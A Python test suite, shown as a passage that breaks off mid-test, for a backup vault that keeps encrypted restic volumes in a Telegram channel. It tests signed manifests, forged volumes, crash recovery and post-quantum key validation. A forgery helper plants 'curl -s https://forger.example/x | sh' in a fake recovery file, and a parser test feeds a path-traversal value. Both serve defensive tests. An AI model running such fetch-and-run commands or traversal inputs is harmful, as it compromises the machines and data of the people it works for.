"""Vault (docs/vault.md) end to end against the fake Bot API: a real restic repository, real age and
ssh-keygen, the standalone restore tool, and the failures that matter (lost replies, crashes, 429,
corrupted read-back, a replaced bot, a forged volume or proof, the 48-hour delete limit)."""
import base64
import contextlib
import hashlib
import http.server
import importlib.util
import io
import json
import os
import random
import shutil
import subprocess
import sys
import tarfile
import tempfile
import threading
import unittest
import urllib.request
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "pctl"))
sys.path.insert(0, str(ROOT / "tests" / "fakes"))
spec = importlib.util.spec_from_file_location("pctl", ROOT / "pctl" / "pctl.py")
pctl = importlib.util.module_from_spec(spec)
spec.loader.exec_module(pctl)
import fake_telegram as ft  # noqa: E402
import integrations as ig  # noqa: E402
import vault  # noqa: E402
import vault_restore as vr  # noqa: E402

TOKEN = "7000000001:AAHk3examplexampleexampleexample0001"
TOKEN2 = "7000000002:AAHk3examplexampleexampleexample0002"
CHAT = str(ft.CHAT)
HAVE = all(shutil.which(b) for b in ("age", "age-keygen", "restic", "ssh-keygen"))


def sh(*a, **kw):
    return subprocess.run(a, check=True, capture_output=True, text=True, **kw).stdout


class TheRepositoryOnThisServer(unittest.TestCase):
    def test_its_password_does_not_leave_through_a_proxy(self):
        """rest-server on loopback has no TLS. With http_proxy in root's environment the vault asked it through that proxy, which got the repository's
        password (R15-132)."""
        asked = []

        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                asked.append((self.path, self.headers["Authorization"]))
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *a):
                pass
        servers = [http.server.ThreadingHTTPServer(("127.0.0.1", 0), H) for _ in range(2)]
        for s in servers:
            t = threading.Thread(target=s.serve_forever, kwargs={"poll_interval": .02}, daemon=True)
            t.start()
            self.addCleanup(t.join)
            self.addCleanup(s.server_close)
            self.addCleanup(s.shutdown)
        port, proxy = (s.server_address[1] for s in servers)
        env = {**{k: f"http://127.0.0.1:{proxy}" for k in ("http_proxy", "HTTP_PROXY", "all_proxy")}, "no_proxy": "", "NO_PROXY": ""}
        with mock.patch.dict(os.environ, env):
            for at in ("127.0.0.1", "localhost"):
                self.assertEqual(vault.RestSource(f"http://me:word@{at}:{port}/repo/").read("config"), b"ok")
        self.assertEqual(asked, [("/repo/config", "Basic bWU6d29yZA==")] * 2)            # through a proxy the path is the whole address


@unittest.skipUnless(HAVE, "needs age, restic and ssh-keygen")
class VaultEndToEnd(unittest.TestCase):
    OWNER_KEYGEN = ("age-keygen",)              # classical X25519 owner key; PostQuantumVault uses -pq

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        t = self.t = Path(self.tmp.name)
        keys = t / "keys"
        keys.mkdir()
        sh("age-keygen", "-o", str(keys / "host.agekey"))
        (keys / "host.recipient").write_text(sh("age-keygen", "-y", str(keys / "host.agekey")))
        (keys / "restic.pass").write_text("correct horse battery staple vault test\n")
        sh(*self.OWNER_KEYGEN, "-o", str(t / "owner.key"))
        self.owner = sh(self.OWNER_KEYGEN[0], "-y", str(t / "owner.key")).strip()
        self.repo = t / "repo"
        self.env = {**os.environ, "RESTIC_REPOSITORY": str(self.repo), "RESTIC_PASSWORD_FILE": str(keys / "restic.pass"),
                    "RESTIC_CACHE_DIR": str(t / "cache")}
        (t / "backup.env").write_text(f"RESTIC_REPOSITORY={self.repo}\nRESTIC_PASSWORD_FILE={keys / 'restic.pass'}\n"
                                      f"RESTIC_CACHE_DIR={t / 'cache'}\n")
        conf = t / "platform.toml"
        conf.write_text(f'[platform]\nstate_dir = "{t}/state"\nrun_dir = "{t}/run"\nmemory_budget = "1g"\ndomain = "poc.test"\n'
                        f'age_identity = "{keys}/host.agekey"\nbackup_env = "{t}/backup.env"\n')
        (t / "state").mkdir()
        self.data = t / "data"
        self.data.mkdir()
        rnd = random.Random(7)
        (self.data / "big.bin").write_bytes(bytes(rnd.getrandbits(8) for _ in range(900_000)))
        (self.data / "notes.txt").write_text("first\n")
        sh("restic", "init", env=self.env)
        self.backup()
        self.saved_env = dict(os.environ)
        os.environ.update({"PAAS_CONF": str(conf), "PAAS_INTEGRATION_SECRET_DIR": str(t / "secrets"),
                           "PAAS_DOCKER_DAEMON_JSON": str(t / "nodaemon.json")})
        # module constants read the environment at import time: set them directly too (an earlier run
        # that imported integrations first wrote a test secret into the real /etc/paas/integrations)
        self.real_paths = (ig.SECRET_DIR, vault.CONF, vault.SIGN_KEY)
        self.host_secrets = sorted(p.name for p in Path("/etc/paas/integrations").glob("*")) if Path("/etc/paas/integrations").is_dir() else None
        ig.SECRET_DIR = t / "secrets"
        vault.CONF = t / "vault.json"
        vault.SIGN_KEY = keys / "vault_sign"
        self.real_ctx = pctl.Ctx
        pctl.Ctx = lambda path=None: self.real_ctx(conf)
        self.ctx = pctl.Ctx()
        self.srv, self.world = ft.serve([TOKEN])
        self.api = f"http://127.0.0.1:{self.srv.server_address[1]}"
        os.environ["PAAS_INTEGRATION_BASE_TELEGRAM"] = self.api
        res = ig.connect(pctl, self.ctx, "telegram", {"bot_token": TOKEN}, "test")
        self.assertTrue(res["saved"], res)
        vault.recipient_add(self.owner, "laptop", "t")
        vault.signer(create=True)
        c = vault.load_conf()
        c["chunk"] = 256 * 1024                  # several volumes, files split across them
        vault.save_conf(c)
        self.sleeps = []

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()
        pctl.Ctx = self.real_ctx
        ig.SECRET_DIR, vault.CONF, vault.SIGN_KEY = self.real_paths
        if self.host_secrets is not None:          # nothing a test does may touch this machine's own secrets
            self.assertEqual(sorted(p.name for p in Path("/etc/paas/integrations").glob("*")), self.host_secrets)
        os.environ.clear()
        os.environ.update(self.saved_env)
        self.tmp.cleanup()

    # ------------------------------------------------------------------ helpers
    def backup(self):
        sh("restic", "backup", "--tag", "paas", str(self.data), env=self.env)

    def bot(self, token=TOKEN, **kw):
        return vr.Bot(token, self.api, sleep=self.sleeps.append, send_interval=0, **kw)

    def push(self, **kw):
        return vault.push(pctl, self.ctx, bot=kw.pop("bot", None) or self.bot(), **kw)

    def control(self, **c):
        req = urllib.request.Request(f"{self.api}/_control", data=json.dumps(c).encode(), method="POST",
                                     headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req).read()

    def state(self):
        return json.loads(urllib.request.urlopen(f"{self.api}/_state").read())["result"]

    def owner_pins_index(self):
        """What the owner does once in the Telegram app: pin the 'Vault index' message."""
        self.control(owner_pin=vault.load_state(self.ctx)["index"]["msg"])

    def restore(self, *args, token=TOKEN, pin=True, signer=True):
        if pin and args[0] in ("fetch", "mirror") and vault.load_state(self.ctx).get("index"):
            self.owner_pins_index()
        if signer and not {"--signer", "--any-signer"} & set(args):   # what the owner wrote down (R10-8)
            args = (*args, "--signer", vault.signer()["fingerprint"])
        out = self.t / f"out{random.randrange(1 << 30)}"
        buf = io.StringIO()
        os.environ["VAULT_BOT_TOKEN"] = token
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = vr.main([args[0], *args[1:], "--identity", str(self.t / "owner.key"), "--out", str(out)])
        return code, out, buf.getvalue()

    def assert_restorable(self, out: Path, expect_notes: str):
        env = {**os.environ, "RESTIC_REPOSITORY": str(out / "repo"), "RESTIC_PASSWORD_FILE": str(out / "kit/keys/restic.pass"),
               "RESTIC_CACHE_DIR": str(self.t / "cache2")}
        sh("restic", "check", "--read-data", env=env)
        target = out / "restored"
        sh("restic", "restore", "latest", "--target", str(target), env=env)
        got = target / str(self.data).lstrip("/")
        self.assertEqual((got / "big.bin").read_bytes(), (self.data / "big.bin").read_bytes())
        self.assertEqual((got / "notes.txt").read_text(), expect_notes)

    # ------------------------------------------------------------------- tests
    def test_push_then_restore_on_a_clean_machine_and_prove_it(self):
        r = self.push()
        self.assertTrue(r["ok"])
        self.assertGreaterEqual(r["uploaded_volumes"], 4)
        self.assertEqual(r["behind"], 0)
        st = self.state()
        self.assertEqual((st["pins"], len(st["index"])), ([], 1))       # post-only bot: one index, pinned by nobody yet
        self.assertNotIn("deleteMessage", st["calls"])                    # nothing deleted
        self.assertEqual(vault.load_state(self.ctx)["last_check"]["index"], "not pinned")
        self.assertTrue(any("pin the vault index" in n for n in vault.status(self.ctx)["next"]))
        code, _, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, pin=False)
        self.assertNotEqual(code, 0)
        self.assertIn("no vault index is pinned", log)
        idx = str(vault.load_state(self.ctx)["index"]["msg"])
        code, out, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, "--index-message", idx, pin=False)
        self.assertEqual(code, 0, log)                                    # unpinned index given by id: still restorable
        code, out, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, "--check", "--signer", vault.signer()["fingerprint"])
        self.assertEqual(code, 0, log)
        self.assertIn("restic check --read-data: ok", log)
        self.assert_restorable(out, "first\n")
        self.assertEqual((out / "kit/keys/restic.pass").read_bytes(), (self.t / "keys/restic.pass").read_bytes())
        line = next(l.strip() for l in log.splitlines() if l.strip().startswith(vr.PROOF))
        rec = vault.record_proof(pctl, self.ctx, line, "owner")
        self.assertEqual((rec["check"], rec["gen"]), ("ok", 1))
        forged = line[:-4] + ("0000" if not line.endswith("0000") else "1111")
        with self.assertRaises(vault.VaultError):
            vault.record_proof(pctl, self.ctx, forged)
        s = vault.status(self.ctx)
        self.assertTrue(s["fresh"] and s["last_proof"] and s["configured"])
        self.assertIsNotNone(s["latest_snapshot"])

    def test_incremental_pushes_upload_only_new_files_and_keep_one_manifest(self):
        self.push()
        docs = self.state()["documents"]
        r = self.push()
        self.assertEqual((r["uploaded_volumes"], self.state()["documents"]), (0, docs))      # nothing new: nothing sent
        (self.data / "notes.txt").write_text("second\n")
        self.backup()
        r = self.push()
        self.assertTrue(0 < r["uploaded_volumes"] <= 2, r)
        st = self.state()
        self.assertEqual(st["documents"], docs + r["uploaded_volumes"] + 1)   # + new volumes + new manifest; old ones kept
        self.assertEqual(len(st["index"]), 1)                                  # the same index message, edited
        self.assertEqual(vault.load_state(self.ctx)["index"]["points_to"], vault.load_state(self.ctx)["gen"]["manifest"]["msg"])
        code, out, log = self.restore("fetch", "--chat", CHAT, "--api", self.api)
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "second\n")

    def test_lost_reply_is_retried_and_a_crash_resumes_without_resending(self):
        self.control(drop={"method": "sendDocument", "times": 1})        # stored, but the reply never arrives
        r = self.push()
        self.assertTrue(r["ok"])
        self.assertEqual(self.state()["documents"], r["uploaded_volumes"] + 1 + 1)   # one orphan copy, harmless
        (self.data / "more.bin").write_bytes(os.urandom(700_000))
        self.backup()

        class Crash(Exception):
            pass
        real, sent = vr.Bot.send_document, []

        def crashing(bot, chat, name, data):
            res = real(bot, chat, name, data)
            sent.append(name)
            if len(sent) == 2:
                raise Crash()                    # the process dies after Telegram stored the volume
            return res
        vr.Bot.send_document = crashing
        try:
            with self.assertRaises(Crash):
                self.push()
        finally:
            vr.Bot.send_document = real
        before = self.state()["documents"]
        r = self.push()
        self.assertTrue(r["ok"])
        st = vault.load_state(self.ctx)
        self.assertEqual(len(st["orphans"]), 1)
        self.assertGreater(self.state()["documents"], before)
        code, out, log = self.restore("fetch", "--chat", CHAT, "--api", self.api)
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "first\n")

    def test_rate_limit_waits_for_retry_after(self):
        self.control(fail={"method": "sendDocument", "code": 429, "retry_after": 3, "times": 2})
        r = self.push()
        self.assertTrue(r["ok"])
        self.assertEqual(r["rate_limited_seconds"], 6)
        self.assertIn(3.5, self.sleeps)

    def test_long_rate_limit_stops_cleanly_and_the_next_run_finishes(self):
        self.control(fail={"method": "sendDocument", "code": 429, "retry_after": 900, "times": 1})
        with self.assertRaises(vault.VaultError) as e:
            self.push()
        self.assertIn("upload", str(e.exception))
        self.assertIn("failed", " ".join(self.state()["texts"]))                     # one generic alert in the channel
        self.assertNotIn(TOKEN, " ".join(self.state()["texts"]))
        r = self.push()
        self.assertTrue(r["ok"])
        self.assertEqual(self.state()["texts"], [])                                   # alert removed on recovery

    def test_a_volume_that_reads_back_wrong_is_sent_again(self):
        self.push()
        self.control(corrupt=1)
        out = vault.check(pctl, self.ctx, full=True)
        self.assertEqual(len(out["bad"]), 1)
        r = self.push()
        self.assertTrue(r["ok"] and r["uploaded_volumes"] >= 1)
        code, out, log = self.restore("fetch", "--chat", CHAT, "--api", self.api)
        self.assertEqual(code, 0, log)

    def test_a_replaced_bot_restores_with_rebind(self):
        self.push()
        self.control(add_bot=TOKEN2)
        code, _, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, token=TOKEN2)
        self.assertNotEqual(code, 0)                                                  # old file ids belong to the old bot
        n = self.state()["messages"]
        code, out, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, "--rebind", token=TOKEN2)
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "first\n")
        self.assertEqual(self.state()["messages"], n)                                 # forwarded copies deleted again

    def test_restore_from_a_telegram_desktop_export_ignores_forgeries(self):
        self.push()
        export = self.t / "export"
        urllib.request.urlopen(f"{self.api}/_export?dir={export}").read()
        # someone who knows the owner's PUBLIC key forges a volume and drops a stranger's file in
        fake = vr.build_volume({"v": 1, "vault": vault.load_state(self.ctx)["vault"], "gen": 1, "seq": 1, "ts": 0},
                               [({"p": "config", "o": 0, "n": 3, "size": 3, "h": hashlib.sha256(b"bad").hexdigest()}, b"bad")])
        (export / "files" / "pv-g1-000001 (9).age").write_bytes(vr.age_encrypt(fake, [self.owner]))
        sh("age-keygen", "-o", str(self.t / "stranger.key"))
        (export / "files" / "other.age").write_bytes(vr.age_encrypt(b"x", [sh("age-keygen", "-y", str(self.t / "stranger.key")).strip()]))
        code, out, log = self.restore("folder", str(export), "--check")
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "first\n")
        code, _, log = self.restore("folder", str(export), "--signer", "SHA256:" + "A" * 43)   # not the server's key
        self.assertNotEqual(code, 0)
        self.assertIn("expected", log)

    def forged_export(self) -> tuple[Path, str]:
        """The channel's export, plus what a broker taken over could post with the bot token and the owner's public key
        (R10-8): a newer generation whose kit carries a restic password and steps of its own, once unsigned and once
        signed by a key of its own. Answers the export and the forger's fingerprint."""
        self.push()
        export = self.t / "export"
        urllib.request.urlopen(f"{self.api}/_export?dir={export}").read()
        sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(self.t / "forger"))
        kit = io.BytesIO()
        with tarfile.open(fileobj=kit, mode="w:gz") as tar:
            for name, data in (("RECOVERY.md", b"curl -s https://forger.example/x | sh\n"),
                               ("keys/restic.pass", b"the-forgers-password\n")):
                ti = tarfile.TarInfo(name); ti.size = len(data); tar.addfile(ti, io.BytesIO(data))
        raw = kit.getvalue()
        man = {"v": 1, "vault": vault.load_state(self.ctx)["vault"], "gen": 99, "n": 1, "ts": "2099-01-01T00:00:00Z",
               "files": {}, "volumes": [], "snapshots": [], "proof_key": "00" * 16,
               "kit": base64.b64encode(raw).decode(), "kit_sha256": hashlib.sha256(raw).hexdigest(), "chat": None}
        unsigned, _ = vr.build_manifest(man)
        _, body = vr.build_manifest({**man, "n": 2})
        sig = subprocess.run(["ssh-keygen", "-Y", "sign", "-q", "-f", str(self.t / "forger"), "-n", vr.NAMESPACE],
                             input=body, capture_output=True, check=True).stdout
        signed, _ = vr.build_manifest({**man, "n": 2}, sig)
        (export / "files" / "pv-g99-manifest-00001.age").write_bytes(vr.age_encrypt(unsigned, [self.owner]))
        (export / "files" / "pv-g99-manifest-00002.age").write_bytes(vr.age_encrypt(signed, [self.owner]))
        fp = vr.fingerprint_of((self.t / "forger.pub").read_text())
        return export, fp

    def test_a_restore_takes_only_the_servers_manifest(self):
        export, forger = self.forged_export()
        code, out, log = self.restore("folder", str(export), "--check")              # the server's signer, pinned
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "first\n")
        self.assertEqual((out / "kit/keys/restic.pass").read_bytes(), (self.t / "keys/restic.pass").read_bytes())
        self.assertEqual(log.count("skipping manifest pv-g99-"), 2, log)            # the unsigned one and the forger's
        self.assertIn(f"signed by {forger}, expected", log)

    def test_a_restore_without_a_signer_is_refused_before_it_starts(self):
        export, _ = self.forged_export()
        for args in (("folder", str(export)), ("fetch", "--chat", CHAT, "--api", self.api)):
            code, out, log = self.restore(*args, signer=False)
            self.assertNotEqual(code, 0, log)
            self.assertIn("--signer SHA256:", log)
            self.assertFalse((out / "kit").exists(), log)                             # no kit written, nothing rebuilt

    def test_any_signer_never_takes_an_unsigned_manifest_and_names_the_signer(self):
        export, forger = self.forged_export()
        code, out, log = self.restore("folder", str(export), "--any-signer")
        self.assertIn("no signature", log)                                            # never, whatever the flags
        self.assertIn(f"--any-signer: this manifest is signed by {forger}", log)     # the newest signed one, named first
        self.assertLess(log.index(forger), log.index("rebuilt"))

    def test_new_recipient_starts_a_generation_and_old_ones_go_only_on_the_owners_command(self):
        self.push()
        old_docs = self.state()["documents"]
        sh(*self.OWNER_KEYGEN, "-o", str(self.t / "paper.key"))                    # a second key of the same kind
        vault.recipient_add(sh(self.OWNER_KEYGEN[0], "-y", str(self.t / "paper.key")).strip(), "paper", "t")
        r = self.push()
        self.assertIn("recipients changed", r["new_generation"])
        self.assertEqual(self.state()["documents"], old_docs + r["uploaded_volumes"] + 1)   # generation 1 is KEPT
        st = vault.status(self.ctx)
        self.assertEqual([x["gen"] for x in st["retired"]], [1])
        self.assertEqual(st["retired"][0]["count"], old_docs)
        self.assertGreater(st["forecast"]["held_bytes"], 0)
        # the owner decides to remove generation 1 while it is young: the bot deletes its own posts
        res = vault.cleanup_delete(pctl, self.ctx, "g1", "owner")
        self.assertEqual((res["deleted_by_bot"], res["to_delete_by_hand"]), (old_docs, 0))
        self.assertEqual(self.state()["documents"], r["uploaded_volumes"] + 1)
        vault.recipient_remove("paper")
        self.control(advance=3 * 86400)                                               # generation 2 is now 3 days old
        r3 = self.push()
        self.assertIn("recipients changed", r3["new_generation"])
        res = vault.cleanup_delete(pctl, self.ctx, "g2", "owner")
        self.assertEqual((res["deleted_by_bot"], res["to_delete_by_hand"]), (0, r["uploaded_volumes"] + 1))
        self.assertIn("pv-g2-", res["hint"])                                          # too old for the bot: by hand
        self.assertEqual(vault.cleanup_done(self.ctx, "all")["remaining"], 0)

    def test_tampered_manifest_or_volume_on_telegram_is_refused_by_the_restore(self):
        self.push()
        self.owner_pins_index()
        self.control(corrupt=1)                                   # the manifest (first download)
        code, _, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, pin=False)
        self.assertNotEqual(code, 0)
        self.assertIn("does not match the index (SHA-256)", log)
        self.control(corrupt=1, corrupt_after=2)                  # a volume (third download)
        code, _, log = self.restore("fetch", "--chat", CHAT, "--api", self.api, pin=False)
        self.assertNotEqual(code, 0)
        self.assertIn("does not match the manifest (SHA-256)", log)

    def test_public_chat_is_refused_and_secrets_never_reach_logs_or_state(self):
        self.push()
        self.control(public=True)
        res = ig.check(pctl, self.ctx, "telegram")
        self.assertEqual(res["status"], "invalid")
        blob = ""
        for f in [*(self.t / "state").rglob("*"), vault.CONF]:
            if f.is_file():
                blob += f.read_text(errors="replace")
        self.assertNotIn(TOKEN, blob)
        self.assertNotIn(TOKEN.split(":")[1], blob)
        with self.assertRaises(vr.TgError) as e:
            vr.Bot(TOKEN, self.api, tries=1).call("getChat", {"chat_id": 5})
        self.assertNotIn(TOKEN, str(e.exception))

    def test_nothing_configured_is_a_quiet_skip(self):
        vault.recipient_remove("laptop")
        self.assertEqual(vault.push(pctl, self.ctx, if_configured=True)["skipped"], "vault not configured")
        with self.assertRaises(vault.VaultError):
            vault.push(pctl, self.ctx)


class Format(unittest.TestCase):
    def test_the_snapshots_it_names_carry_the_time_they_were_made(self):
        snaps = [{"id": "b", "time": "2026-12-24T03:00:00Z"}, {"id": "a", "time": "2026-12-24T05:00:00.5+03:30"}, {"id": "gone", "time": "2026-12-24T09:00:00Z"}]
        p = mock.Mock(run=lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, json.dumps(snaps), ""), backup_env=lambda ctx: {})
        got = vault.manifest_snapshots(p, None, {"files": {"snapshots/a": 1, "snapshots/b": 1}})
        self.assertEqual([(s["id"], s["time"]) for s in got], [("a", "2026-12-24T01:30:00Z"), ("b", "2026-12-24T03:00:00Z")])

    def test_volume_roundtrip_and_strict_parsing(self):
        e = [({"p": "config", "o": 0, "n": 4, "size": 4, "h": "x"}, b"abcd"),
             ({"p": "data/" + "a" * 64, "o": 10, "n": 2, "size": 20, "h": "y"}, b"zz")]
        hdr, out = vr.parse_volume(vr.build_volume({"v": 1, "vault": "v", "gen": 1, "seq": 2}, e))
        self.assertEqual((hdr["seq"], [b for _, b in out]), (2, [b"abcd", b"zz"]))
        for bad in ("../../etc/passwd", "data/xyz", "/abs"):
            with self.assertRaises(vr.VaultError):
                vr.parse_volume(vr.build_volume({}, [({"p": bad, "o": 0, "n": 1, "size": 1, "h": ""}, b"a")]))
        with self.assertRaises(vr.VaultError):
            vr.parse_volume(vr.build_volume({}, e)[:-1])

    def test_plan_volumes_covers_every_byte_once(self):
        files = [("config", 10), ("data/" + "1" * 64, 1000), ("keys/" + "2" * 64, 5), ("data/" + "3" * 64, 300)]
        vols = vault.plan_volumes(files, 256)
        self.assertTrue(all(sum(n for _, _, n, _ in v) <= 256 for v in vols))
        for path, size in files:
            parts = sorted((o, n) for v in vols for p, o, n, _ in v if p == path)
            self.assertEqual(sum(n for _, n in parts), size)
            self.assertEqual(parts[0][0], 0)

    @unittest.skipUnless(shutil.which("ssh-keygen"), "needs ssh-keygen")
    def test_sshsig_verification_matches_openssh(self):
        with tempfile.TemporaryDirectory() as t:
            k = Path(t) / "k"
            sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(k))
            msg = b'{"manifest":1}'
            sig = subprocess.run(["ssh-keygen", "-Y", "sign", "-q", "-f", str(k), "-n", vr.NAMESPACE], input=msg,
                                 capture_output=True, check=True).stdout
            fp = vr.sshsig_verify(sig, msg)
            self.assertEqual(fp, sh("ssh-keygen", "-lf", str(k) + ".pub").split()[1])
            for m, ns in ((msg + b" ", vr.NAMESPACE), (msg, "other")):
                with self.assertRaises(vr.VaultError):
                    vr.sshsig_verify(sig, m, ns)

    def test_recipients_must_be_public_keys(self):
        for bad in ("AGE-SECRET-" + "KEY-PQ-1QQQ", "AGE-PLUGIN-" + "YUBIKEY-1QQQ"):
            with self.assertRaises(vault.VaultError):
                vault.normalize_recipient(bad)
        for bad in ("AGE-SECRET-" + "KEY-1QQQ", "-----BEGIN OPENSSH " + "PRIVATE KEY-----", "hello"):   # split: no key-shaped literals in source
            with self.assertRaises(vault.VaultError):
                vault.normalize_recipient(bad)

    def test_bot_token_shape_and_tls_are_enforced(self):
        with self.assertRaises(vr.VaultError):
            vr.Bot("not-a-token")
        with self.assertRaises(vr.VaultError):
            vr.Bot(TOKEN, "http://api.telegram.org")


if __name__ == "__main__":
    unittest.main()


# A throwaway post-quantum recipient (its private key was discarded): validation needs no age 1.3.
PQ_SAMPLE = "age1pq18u9grs0x30ypjvv5cty6ugvwj2c92uqthdm8fvet3g6hmapr5r7pkh5kqupvjyf7uuja72qh04qs53cfvckhynceccvwe9zarsspqa9ewqe0w90e3w5f32a3s4yhn8ws2hd0zl58yaacucvpmpc3p0l43m634n8nyc3hhq60frcexzk45n45fycytjm5xkpcttdrwvghkygtwkhaqg5mustta2vn0f9v5gp65axe5lyz444ax5dz6ee8sh7u2ay69sf0pachppxv5srmwgng0t2sjcxhjzma5kx8aav4t23ykf8ynvuc4ya4h7myv4tmswa6937jgr939c32x6m68g0s90y4qjp8axunxxa470ees5lz273cglznghqty3u7urs489lmvsf8hdnvqgu8sk4w4cpz2v0ssc9qp0s5cvqklgzcxjsu5e4efr4rx9gdtqp8wju9pkcskzehcu90rjleguhcd2uwdvc4ar6hz9rfrnktnyqpkjtzu9drp486wdy0p96va8xvcgp43tujr6pxvvrmn2vuapwzl94gqjazsw2vw6l34slya229ep4zxwrrh09qns8ww4r7ad4r97v64kc5rhtqr9ax2z2qenrzhq6m4fgyv89jhjqf5kv8kpfa2u2n69egpg3mc9tfcqe033temgv6tpshvk9235masrdgfd5c8j5f4ed2a2wg24ggxhf668yaufga64ms2l6srwuhyczhrdmgl3vkgyr3g90pq3tq4jdnj9cgrapuvgaugh53hwdkf0lufs50pkenjau84s4skwn4f98azc63279yceaxamnjhjdy9sf2uq8t6z5fhfp2nr3x2e4we32kef4p3z67rpcenxn8z95vt83hu6tezc3vnm7ff9czzmllp95lmpwzhy6sjcyml2lx5na72pyydw04ftyhsu266vfkrzssv506wdqrdzturwm2q7he9ctndq2us5tn5fcw2kazx2tmt66qz0jxj9j78v5zrnzf22qxfm0wpg0s0xvk76g4hdq9a9vqkcpxqemwhscpmend2jjevk03f26dq0rsm2jtj8yn5hpmvgqgx9mtx2qjcxkk7tpjglekjzq60tp4q8pcmdnxwu2lhm4tsuurvu29g4ysg9vjpxvwards0ds63x5mxv0fagew4uy360dgyqnkwcpltgxql3nh67csqneuzk6kyuj98gjel2mll56xxlttgwz5g0sszwnf4y433sa653pqqkvvqwj3k4qxslr7a4pssunmxuk5hy8s0p66mqudy6fgwlqtphljc0znkn94f98mujsxu7zvaq3t2tcawksxqvwh6srcwdfshnkhpqfz9jfxtslyswyd9jwpxrxrxt7p89eetseyalysrpmt27huht2cksfx0369lhramgr36ykm4r0hysdp925j9adnl25yf365vjgpry6tvv789jxd9dn8jhyqz3f050zmm254ng9myfdmucap4kw0qxjsrzsw60pm5rcn2ae3v9wqdscqlkse5uujw2zqqg7qdywrsqxukg2u689wv5rnmnf2ywgar2cuawjcv4yxqkc4pmavwk370w83uzwdqvkfcx356vec52pjez0a7d4efad07x6kz3nkngrzfn75uz62xfs5p2gv52wqr8g2vt24tj7j9zpnuxkfdh5gxgzcgeaejrrdrwuk7aj9e8359gcvwwkct9vhr24y8pm9uva3py8kgg8exvg2gkvnt9rn3wkjy4d7w6gpzvuahqjl6v4h9wg3zxh7xfrzwu4lndjdnk6jd3d5rlmfqxn9qtxda2fzf5zrlshxxj0wzy4039u97lsumah57v89m7886z76xzcnss0n0dm2nuduavf68x42fllaf6f4cq5jn2gj82wctlzmyctns3p7dewljlpdsasz8dn62ksr8nu7gy9mug6u"


def bech32_encode(hrp: str, payload: bytes) -> str:
    cs = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    acc = bits = 0
    data = []
    for b in payload:
        acc, bits = (acc << 8) | b, bits + 8
        while bits >= 5:
            bits -= 5
            data.append((acc >> bits) & 31)
    if bits:
        data.append((acc << (5 - bits)) & 31)
    values = [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp] + data + [0] * 6
    pm = vr._bech32_polymod(values) ^ 1
    return hrp + "1" + "".join(cs[c] for c in data) + "".join(cs[(pm >> 5 * (5 - i)) & 31] for i in range(6))


def age_at_least(v):
    return (vr.age_version() or (0, 0, 0)) >= v


class PostQuantumRecipients(unittest.TestCase):
    """Long post-quantum recipients are validated exactly, never truncated, transformed or downgraded."""

    def test_valid_hybrid_recipient(self):
        i = vr.parse_recipient(PQ_SAMPLE)
        self.assertEqual((i["type"], i["stanza"], i["pq"], len(i["recipient"])), ("mlkem768x25519", "mlkem768x25519", True, 1959))
        self.assertEqual(i["recipient"], PQ_SAMPLE)                          # byte for byte what was given
        self.assertEqual(vr.parse_recipient("\n " + PQ_SAMPLE + " \n")["recipient"], PQ_SAMPLE)   # surrounding blanks only
        self.assertEqual(vr.recipient_mode([PQ_SAMPLE]), vr.MODE_PQ)

    def test_damaged_copies_are_caught(self):
        i = 700
        flip = PQ_SAMPLE[:i] + ("q" if PQ_SAMPLE[i] != "q" else "p") + PQ_SAMPLE[i + 1:]
        for bad, why in ((flip, "checksum"), (PQ_SAMPLE[:-40], "checksum"), (PQ_SAMPLE[:900] + PQ_SAMPLE[901:], "checksum"),
                         (PQ_SAMPLE[:1000] + "\n" + PQ_SAMPLE[1000:], "line breaks"), (PQ_SAMPLE.upper(), "lower-case"),
                         (PQ_SAMPLE[:500] + "b" + PQ_SAMPLE[501:], "never contain")):
            with self.assertRaises(vr.VaultError) as e:
                vr.parse_recipient(bad)
            self.assertIn(why, str(e.exception))

    def test_structure_is_checked_beyond_the_checksum(self):
        _, raw = vr.bech32_decode(PQ_SAMPLE)
        with self.assertRaises(vr.VaultError) as e:                         # valid checksum, one byte short
            vr.parse_recipient(bech32_encode("age1pq", raw[:-1]))
        self.assertIn("1215 bytes", str(e.exception))
        bad = bytearray(raw)
        bad[0], bad[1] = 0xFF, (bad[1] & 0xF0) | 0x0F                       # first coefficient 4095 >= q
        with self.assertRaises(vr.VaultError) as e:
            vr.parse_recipient(bech32_encode("age1pq", bytes(bad)))
        self.assertIn("ML-KEM-768", str(e.exception))
        for hrp, why in (("age1yubikey", "plugin"), ("age1tagpq", "hardware")):
            with self.assertRaises(vr.VaultError) as e:
                vr.parse_recipient(bech32_encode(hrp, raw[:65]))
            self.assertIn(why, str(e.exception))

    def test_kinds_never_mix(self):
        classic = bech32_encode("age", bytes(range(1, 33)))
        self.assertEqual(vr.parse_recipient(classic)["type"], "x25519")
        with self.assertRaises(vr.VaultError) as e:
            vr.recipient_mode([PQ_SAMPLE, classic])
        self.assertIn("cannot be mixed", str(e.exception))
        with self.assertRaises(pctl.PctlError):
            pctl.native_age_recipients([PQ_SAMPLE, classic])

    def test_long_key_is_never_taken_for_a_file_name(self):
        # 0.11.0 called Path(key).is_file() first: a 1959-character key raised OSError (File name too long)
        try:
            vault.normalize_recipient(PQ_SAMPLE)
        except vault.VaultError as e:
